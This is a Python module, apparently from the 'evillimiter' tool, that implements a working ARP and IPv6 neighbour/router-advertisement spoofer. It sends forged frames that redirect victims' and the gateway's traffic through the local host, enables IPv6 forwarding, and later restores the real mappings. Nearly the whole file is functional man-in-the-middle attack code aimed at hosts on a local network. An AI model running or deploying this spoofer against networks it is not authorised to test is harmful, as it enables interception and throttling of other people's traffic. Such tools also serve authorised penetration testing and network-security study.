"""
ARP/NDP spoofer.

Frames are pre-built per host and sent from a single worker thread. Public
methods submit commands to that worker and wait for the result; when the
worker is not running they execute inline under a lock. Restores are sent
several times on remove/stop/update so victims relearn the real neighbour
mapping even when one frame is lost.
"""

from __future__ import annotations

import concurrent.futures
import ipaddress
import queue
import random
import threading
import time
from dataclasses import dataclass, field
from typing import Callable, Dict, List, Optional, Sequence

from evillimiter.console.io import IO
from .errors import SpooferError
from .host import Host
from .raw_socket_utils import (
    create_raw_socket,
    serialize_arp_packet,
    serialize_neighbor_advertisement,
    serialize_router_advertisement,
)

ALL_NODES = "ff02::1"
RA_LIFETIME = 1800
RESTORE_REPEATS = 3
RESTORE_SPACING = 0.6
MAX_SOCKET_ERRORS = 5
INTERVAL_MIN = 0.5
INTERVAL_MAX = 5.0
INTERVAL_DEFAULT = 2.0
JITTER = 0.2
BACKOFF_MAX = 30.0
AGGRESSIVE_BYTES_PER_S = 50 * 1024
MODERATE_BYTES_PER_S = 1 * 1024


@dataclass
class SpooferStatus:
    running: bool
    hosts: int
    interface_failures: int
    host_failures: Dict[str, int] = field(default_factory=dict)
    ipv6_mitm_available: bool = False


@dataclass
class _Entry:
    host: Host
    frames: List[bytes]
    next_due: float = 0.0
    consecutive_failures: int = 0


def _usable_v6(addresses) -> List[str]:
    out = []
    for item in addresses:
        parsed = ipaddress.IPv6Address(item.address)
        if parsed.is_multicast or parsed.is_unspecified or parsed.is_loopback:
            continue
        out.append(item.address)
    return out


class ARPSpoofer:
    COMMAND_TIMEOUT = 5.0

    def __init__(
        self,
        interface: str,
        gateway_ip: str,
        gateway_mac: str,
        *,
        local_mac: str,
        gateway_ipv6: Optional[str] = None,
        local_ipv6: Optional[str] = None,
        monitor=None,
        packet_sender: Optional[Callable[[bytes], None]] = None,
        on_interface_failure: Optional[Callable[[], None]] = None,
        enable_ipv6_forwarding: Optional[Callable[[], None]] = None,
        restore_ipv6_forwarding: Optional[Callable[[], None]] = None,
        clock=time.monotonic,
        socket_factory=None,
    ):
        self.interface = interface
        self.gateway_ip = gateway_ip
        self.gateway_mac = gateway_mac.lower()
        self.local_mac = local_mac.lower()
        self.gateway_ipv6 = gateway_ipv6
        self.local_ipv6 = local_ipv6
        self.monitor = monitor
        self._packet_sender = packet_sender
        self._on_interface_failure = on_interface_failure
        self._enable_forwarding = enable_ipv6_forwarding
        self._restore_forwarding = restore_ipv6_forwarding
        self._clock = clock
        self._socket_factory = socket_factory

        self._lock = threading.RLock()
        self._queue: "queue.Queue" = queue.Queue()
        self._thread: Optional[threading.Thread] = None
        self._sender: Optional[Callable[[bytes], None]] = None
        self._socket = None
        self._running = False
        self._entries: Dict[str, _Entry] = {}
        self._forward_on = False
        self._interface_down = False
        self._socket_errors = 0
        self._interface_failures = 0
        self._host_failures: Dict[str, int] = {}

    # ---- public API -------------------------------------------------------

    @property
    def ipv6_mitm_available(self) -> bool:
        return bool(self.gateway_ipv6 and self.local_ipv6)

    def start(self) -> None:
        with self._lock:
            if self._running:
                return
            if self._packet_sender is not None:
                self._sender = self._packet_sender
            else:
                factory = self._socket_factory or create_raw_socket
                try:
                    self._socket = factory(self.interface)
                except OSError as exc:
                    raise SpooferError(
                        f"cannot open raw socket on {self.interface}: {exc}"
                    ) from exc
                self._sender = self._socket.send
            self._running = True
            self._interface_down = False
            self._socket_errors = 0
            self._interface_failures = 0
            self._host_failures = {}
            self._thread = threading.Thread(
                target=self._run, daemon=True, name="ARPSpoofer-Worker"
            )
            self._thread.start()

    def stop(self, timeout: float = 2.0) -> None:
        if not self._running:
            return
        thread = self._thread
        if thread is not None and thread.is_alive() and (
            threading.current_thread() is not thread
        ):
            try:
                self._submit(self._do_stop, timeout=timeout)
            except SpooferError as exc:
                IO.warning(f"[ARPSpoofer] stop timed out: {exc}")
            thread.join(timeout=timeout)
        else:
            self._do_stop()
        self._thread = None

    def add(self, host: Host) -> None:
        self._call(self._do_add, host)

    def remove(self, host: Host, restore: bool = True) -> None:
        self._call(self._do_remove, host, restore)

    def update_host(
        self,
        host: Host,
        old_primary_ip: Optional[str] = None,
        old_ipv6_addresses: Sequence[str] = (),
    ) -> None:
        self._call(self._do_update, host, old_primary_ip, tuple(old_ipv6_addresses))

    def set_gateway_ipv6(self, address: Optional[str]) -> None:
        self._call(self._do_set_gateway_ipv6, address)

    def status(self) -> SpooferStatus:
        return self._call(self._do_status)

    # ---- command plumbing -------------------------------------------------

    def _call(self, fn, *args):
        thread = self._thread
        if (
            self._running
            and thread is not None
            and thread.is_alive()
            and threading.current_thread() is not thread
        ):
            return self._submit(fn, *args)
        with self._lock:
            return fn(*args)

    def _submit(self, fn, *args, timeout: Optional[float] = None):
        """Run fn on the worker and wait.

        On timeout a still-queued command is cancelled and SpooferError is raised
        with the command NOT applied. A command already running is awaited to
        completion so its outcome is never reported as failed when it applied.
        """
        future: concurrent.futures.Future = concurrent.futures.Future()
        self._queue.put((fn, args, future))
        try:
            return future.result(timeout=self.COMMAND_TIMEOUT if timeout is None else timeout)
        except concurrent.futures.TimeoutError as exc:
            if future.cancel():
                raise SpooferError("spoofer busy: command not applied") from exc
            return future.result()

    def _run(self) -> None:
        while self._running:
            try:
                item = self._queue.get(timeout=self._wait_time())
            except queue.Empty:
                item = None
            if item is not None:
                fn, args, future = item
                if future.set_running_or_notify_cancel():
                    try:
                        future.set_result(fn(*args))
                    except BaseException as exc:  # propagate to submitter
                        future.set_exception(exc)
            if self._running:
                try:
                    self._tick()
                except Exception as exc:  # keep worker alive
                    IO.error(f"[ARPSpoofer] worker error: {exc}")
        self._fail_pending()

    def _fail_pending(self) -> None:
        while True:
            try:
                _fn, _args, future = self._queue.get_nowait()
            except queue.Empty:
                return
            if future.set_running_or_notify_cancel():
                future.set_exception(SpooferError("spoofer stopped"))

    def _wait_time(self) -> float:
        if not self._entries:
            return 0.5
        now = self._clock()
        due = min(entry.next_due for entry in self._entries.values())
        return min(0.5, max(0.01, due - now))

    # ---- commands (run on worker or inline under lock) ---------------------

    def _do_add(self, host: Host) -> None:
        if not self._running:
            raise SpooferError("spoofer is not running")
        if self._is_protected(host):
            return
        frames = self._build_frames(host)
        if not frames:
            return
        key = host.mac
        previous = self._entries.get(key)
        self._entries[key] = _Entry(host=host, frames=frames)
        try:
            self._sync_forwarding()
        except SpooferError:
            if previous is None:
                self._entries.pop(key, None)
            else:
                self._entries[key] = previous
            raise
        self._burst(self._entries[key])
        self._mark_spoofed(host, key)

    def _do_remove(self, host: Host, restore: bool) -> None:
        self._entries.pop(host.mac, None)
        if restore:
            self._send_restore(self._restore_frames(host.mac, host))
        host.spoofed = False
        self._sync_forwarding(quiet=True, send_ra=restore)

    def _do_update(
        self, host: Host, old_primary_ip: Optional[str], old_v6: tuple
    ) -> None:
        entry = self._entries.get(host.mac)
        if entry is None:
            return
        new_v4 = [a.address for a in host.ipv4_addresses]
        new_v6 = {a.address for a in host.ipv6_addresses}
        stale: List[bytes] = []
        if old_primary_ip and old_primary_ip not in new_v4:
            stale += self._gateway_restore_v4(host.mac, old_primary_ip)
        stale_v6 = [v for v in old_v6 if v not in new_v6]
        if stale_v6 and self.ipv6_mitm_available:
            stale += self._gateway_restore_v6(host.mac, stale_v6)
        if stale:
            self._send_restore(stale)
        entry.host = host
        entry.frames = self._build_frames(host)
        entry.consecutive_failures = 0
        self._sync_forwarding()
        self._burst(entry)
        self._mark_spoofed(host, host.mac)

    def _mark_spoofed(self, host: Host, key: str) -> None:
        if not self._running:
            host.spoofed = False
            self._entries.pop(key, None)
            raise SpooferError("interface failed while spoofing host")
        host.spoofed = True

    def _do_set_gateway_ipv6(self, address: Optional[str]) -> None:
        self.gateway_ipv6 = address
        for entry in self._entries.values():
            entry.frames = self._build_frames(entry.host)
        self._sync_forwarding(quiet=True)
        if self._running:
            for entry in list(self._entries.values()):
                self._burst(entry)

    def _do_status(self) -> SpooferStatus:
        return SpooferStatus(
            running=self._running,
            hosts=len(self._entries),
            interface_failures=self._interface_failures,
            host_failures=dict(self._host_failures),
            ipv6_mitm_available=self.ipv6_mitm_available,
        )

    def _do_stop(self) -> None:
        if not self._running:
            return
        for entry in list(self._entries.values()):
            self._send_restore(self._restore_frames(entry.host.mac, entry.host))
            entry.host.spoofed = False
        self._entries.clear()
        self._running = False
        self._sync_forwarding(quiet=True)
        sock, self._socket = self._socket, None
        self._sender = None
        if sock is not None:
            try:
                sock.close()
            except Exception:
                pass

    # ---- scheduling -------------------------------------------------------

    def _tick(self) -> None:
        if self._interface_down:
            return
        now = self._clock()
        for entry in list(self._entries.values()):
            if entry.next_due <= now:
                self._burst(entry)

    def _burst(self, entry: _Entry) -> None:
        if not self._running:
            return
        ok = True
        for frame in entry.frames:
            if not self._try_send(frame):
                ok = False
        now = self._clock()
        mac = entry.host.mac
        if ok:
            entry.consecutive_failures = 0
            entry.next_due = now + self._interval(entry.host)
        else:
            entry.consecutive_failures += 1
            self._host_failures[mac] = self._host_failures.get(mac, 0) + 1
            entry.next_due = now + min(
                BACKOFF_MAX, 0.5 * (2 ** entry.consecutive_failures)
            )

    def _try_send(self, frame: bytes) -> bool:
        if self._sender is None or self._interface_down:
            return False
        try:
            self._sender(frame)
        except OSError:
            self._socket_errors += 1
            if self._socket_errors >= MAX_SOCKET_ERRORS:
                self._fail_interface()
            return False
        except Exception:
            return False
        self._socket_errors = 0
        return True

    def _fail_interface(self) -> None:
        if self._interface_down:
            return
        self._interface_down = True
        self._interface_failures += 1
        self._running = False  # stop scheduling; worker exits after this command
        for entry in self._entries.values():
            entry.host.spoofed = False
        self._entries.clear()
        sock, self._socket = self._socket, None
        self._sender = None
        if sock is not None:
            try:
                sock.close()
            except Exception:
                pass
        IO.error("[ARPSpoofer] interface send failures exceeded threshold")
        if self._on_interface_failure is not None:
            try:
                self._on_interface_failure()
            except Exception as exc:
                IO.error(f"[ARPSpoofer] interface failure callback error: {exc}")

    def _send_restore(self, frames: List[bytes]) -> None:
        # The kernel drops an ARP reply that lands inside its neigh locktime
        # (~0.5 s) of the previous change, so repeats are spaced past it.
        for i in range(RESTORE_REPEATS):
            if i:
                time.sleep(RESTORE_SPACING)
            for frame in frames:
                self._try_send(frame)

    def _interval(self, host: Host) -> float:
        base = INTERVAL_DEFAULT
        if self.monitor is not None:
            try:
                snap = self.monitor.snapshot(host)
                if snap is not None:
                    bytes_per_s = (
                        snap.upload_rate.rate + snap.download_rate.rate
                    ) / 8
                    if bytes_per_s >= AGGRESSIVE_BYTES_PER_S:
                        base = INTERVAL_MIN
                    elif bytes_per_s < MODERATE_BYTES_PER_S:
                        base = INTERVAL_MAX
            except Exception:
                base = INTERVAL_DEFAULT
        jittered = base * random.uniform(1 - JITTER, 1 + JITTER)
        return min(INTERVAL_MAX, max(INTERVAL_MIN, jittered))

    # ---- frame builders ---------------------------------------------------

    def _is_protected(self, host: Host) -> bool:
        if host.mac in (self.local_mac, self.gateway_mac):
            return True
        v4 = {a.address for a in host.ipv4_addresses}
        if self.gateway_ip in v4:
            return True
        v6 = {a.address for a in host.ipv6_addresses}
        return bool(self.gateway_ipv6 and self.gateway_ipv6 in v6)

    def _build_frames(self, host: Host) -> List[bytes]:
        frames: List[bytes] = []
        v4 = host.ipv4_addresses
        if v4:
            frames += self._poison_v4(host.mac, v4[0].address)
        if self.ipv6_mitm_available:
            victims = _usable_v6(host.ipv6_addresses)
            if victims:
                frames += self._poison_v6(host.mac, victims)
        return frames

    def _poison_v4(self, victim_mac: str, victim_ip: str) -> List[bytes]:
        to_victim = serialize_arp_packet(
            src_mac=self.local_mac,
            dst_mac=victim_mac,
            src_ip=self.gateway_ip,
            dst_ip=victim_ip,
            operation=2,
        )
        to_gateway = serialize_arp_packet(
            src_mac=self.local_mac,
            dst_mac=self.gateway_mac,
            src_ip=victim_ip,
            dst_ip=self.gateway_ip,
            operation=2,
        )
        return [to_victim, to_gateway]

    def _poison_v6(self, victim_mac: str, victims: List[str]) -> List[bytes]:
        frames: List[bytes] = []
        for victim in victims:
            frames.append(
                serialize_neighbor_advertisement(
                    src_mac=self.local_mac,
                    src_ipv6=self.gateway_ipv6,
                    target_ipv6=self.gateway_ipv6,
                    target_mac=self.local_mac,
                    dst_ipv6=victim,
                    dst_mac=victim_mac,
                    router=True,
                )
            )
            frames.append(
                serialize_neighbor_advertisement(
                    src_mac=self.local_mac,
                    src_ipv6=victim,
                    target_ipv6=victim,
                    target_mac=self.local_mac,
                    dst_ipv6=self.gateway_ipv6,
                    dst_mac=self.gateway_mac,
                )
            )
            frames.append(
                serialize_router_advertisement(
                    src_mac=self.local_mac,
                    src_ipv6=self.local_ipv6,
                    router_lifetime=RA_LIFETIME,
                    dst_ipv6=victim,
                    dst_mac=victim_mac,
                )
            )
        return frames

    def _gateway_restore_v4(self, victim_mac: str, victim_ip: str) -> List[bytes]:
        # ARP sender carries the real victim MAC; Ethernet source stays attacker
        # so the switch CAM table is not poisoned with a victim/gateway MAC.
        return [
            serialize_arp_packet(
                src_mac=victim_mac,
                dst_mac=self.gateway_mac,
                src_ip=victim_ip,
                dst_ip=self.gateway_ip,
                operation=2,
                eth_src_mac=self.local_mac,
            )
        ]

    def _gateway_restore_v6(self, victim_mac: str, victims: List[str]) -> List[bytes]:
        return [
            serialize_neighbor_advertisement(
                src_mac=self.local_mac,
                src_ipv6=victim,
                target_ipv6=victim,
                target_mac=victim_mac,
                dst_ipv6=self.gateway_ipv6,
                dst_mac=self.gateway_mac,
            )
            for victim in victims
        ]

    def _restore_frames(self, victim_mac: str, host: Host) -> List[bytes]:
        frames: List[bytes] = []
        for address in host.ipv4_addresses[:1]:
            frames.append(
                serialize_arp_packet(
                    src_mac=self.gateway_mac,
                    dst_mac=victim_mac,
                    src_ip=self.gateway_ip,
                    dst_ip=address.address,
                    operation=2,
                    eth_src_mac=self.local_mac,
                )
            )
            frames += self._gateway_restore_v4(victim_mac, address.address)
        if self.ipv6_mitm_available:
            victims = _usable_v6(host.ipv6_addresses)
            for victim in victims:
                frames.append(
                    serialize_neighbor_advertisement(
                        src_mac=self.local_mac,
                        src_ipv6=self.gateway_ipv6,
                        target_ipv6=self.gateway_ipv6,
                        target_mac=self.gateway_mac,
                        dst_ipv6=victim,
                        dst_mac=victim_mac,
                        router=True,
                    )
                )
            if victims:
                frames += self._gateway_restore_v6(victim_mac, victims)
        return frames

    def _ra_lifetime_zero(self) -> List[bytes]:
        if not self.local_ipv6:
            return []
        return [self._ra_frame_zero()]

    def _ra_frame_zero(self) -> bytes:
        return serialize_router_advertisement(
            src_mac=self.local_mac,
            src_ipv6=self.local_ipv6,
            router_lifetime=0,
            dst_ipv6=ALL_NODES,
        )

    def _sync_forwarding(self, quiet: bool = False, send_ra: bool = True) -> None:
        """Enable IPv6 forwarding when IPv6 victims exist; undo it otherwise."""
        wanted = self.ipv6_mitm_available and any(
            _usable_v6(entry.host.ipv6_addresses) for entry in self._entries.values()
        )
        if wanted and not self._forward_on:
            if self._enable_forwarding is not None:
                try:
                    self._enable_forwarding()
                except Exception as exc:
                    if quiet:
                        IO.error(f"[ARPSpoofer] enable forwarding failed: {exc}")
                        return
                    raise SpooferError(
                        f"cannot enable IPv6 forwarding: {exc}"
                    ) from exc
            self._forward_on = True
        elif not wanted and self._forward_on:
            if send_ra:
                self._send_restore(self._ra_lifetime_zero())
            if self._restore_forwarding is not None:
                try:
                    self._restore_forwarding()
                except Exception as exc:
                    IO.error(f"[ARPSpoofer] restore forwarding failed: {exc}")
            self._forward_on = False
